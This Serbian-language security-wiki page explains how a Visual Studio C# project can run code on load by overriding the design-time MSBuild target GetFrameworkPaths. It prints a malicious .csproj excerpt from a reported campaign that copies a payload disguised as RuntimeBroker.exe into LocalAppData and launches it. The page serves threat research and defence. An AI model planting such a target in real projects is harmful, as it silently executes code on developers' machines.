# <span class="translation-source-anchor" id="visual-studio-project-design-time-msbuild-execution"></span>MSBuild izvršavanje u vreme dizajna u Visual Studio projektu

{{#include ../banners/hacktricks-training.md}}

Otvaranje C# projekta u Visual Studio-u nije pasivno čitanje. Njegova kompilacija u vreme dizajna poziva imenovane MSBuild ciljeve radi inicijalizacije IntelliSense-a, referenci i otklanjanja grešaka **pre** nego što programer izabere Build ili Run. `GetFrameworkPaths` je jedan od tih ciljeva. Projekat koji ga ponovo definiše može da pretvori učitavanje projekta u izvršavanje koda u kontekstu korisnika, bez zasebnog klika na payload.<sup>[[1]](#references)[[2]](#references)</sup>

Prijavljeni projekat je deklarisao datoteke resursa, a zatim upotrebio `MakeDir`, `Copy` i `Exec` unutar svoje zamenske mete da pripremi i pokrene payload smešten u istom direktorijumu. Ovaj skraćeni izvod čuva putanju izvršavanja prikazanu na slici 6 izvornog materijala; pripada unutar datoteke `.csproj`, a ne u samostalnoj XML datoteci.<sup>[[1]](#references)</sup>

```xml
<ItemGroup>
  <ResourceFiles Include="Resources\**\*.*" />
</ItemGroup>
<Target Name="GetFrameworkPaths">
  <MakeDir Directories="$(LocalAppData)\Microsoft\RuntimeBrokers" />
  <Copy SourceFiles="@(ResourceFiles)"
        DestinationFolder="$(LocalAppData)\Microsoft\RuntimeBrokers\%(RecursiveDir)"
        SkipUnchangedFiles="true" />
  <Exec Command='start "" "$(LocalAppData)\Microsoft\RuntimeBrokers\RuntimeBroker.exe"' />
</Target>
```

**Redosled uvoza je važan:** MSBuild koristi *poslednju* definiciju targeta. Nije zagarantovano da će target definisan u projektnoj datoteci zameniti Microsoftov target ako ga kasniji uvoz ponovo definiše. Projekti u stilu SDK-a koji koriste `<Project Sdk="...">` implicitno uvoze SDK targete nakon tela projekta, zato pregledajte redosled uvoza nakon evaluacije umesto da pretpostavljate da ovo tačno prepisivanje funkcioniše u svakom projektu. `MSBuild.exe -preprocess:expanded.xml project.csproj` proširuje uvoze bez izgradnje projekta i može pomoći da pronađete efektivnu definiciju targeta.<sup>[[3]](#references)[[4]](#references)</sup>

Ovo je površina za izvršavanje developerskih projekata, a ne instalacija VSIX ekstenzije i samo po sebi ne predstavlja eskalaciju privilegija. Ako staged izvršna datoteka koristi zlonamerni susedni `.exe.config` ili DLL, nastavite sa [otimanjem AppDomainManager-a i bočnim učitavanjem DLL-a](../windows-hardening/windows-local-privilege-escalation/dll-hijacking/).

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Unit 42 - Kampanja Blinder Tunnel cilja iračku infrastrukturu](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [2] [Microsoft Learn - Integracija u Visual Studio (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/visual-studio-integration-msbuild?view=visualstudio)
- [3] [Microsoft Learn - Targeti u MSBuild-u](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-targets)
- [4] [Microsoft Learn - Referenca komandne linije za MSBuild](https://learn.microsoft.com/en-us/visualstudio/msbuild/msbuild-command-line-reference?view=visualstudio)

{{#include ../banners/hacktricks-training.md}}
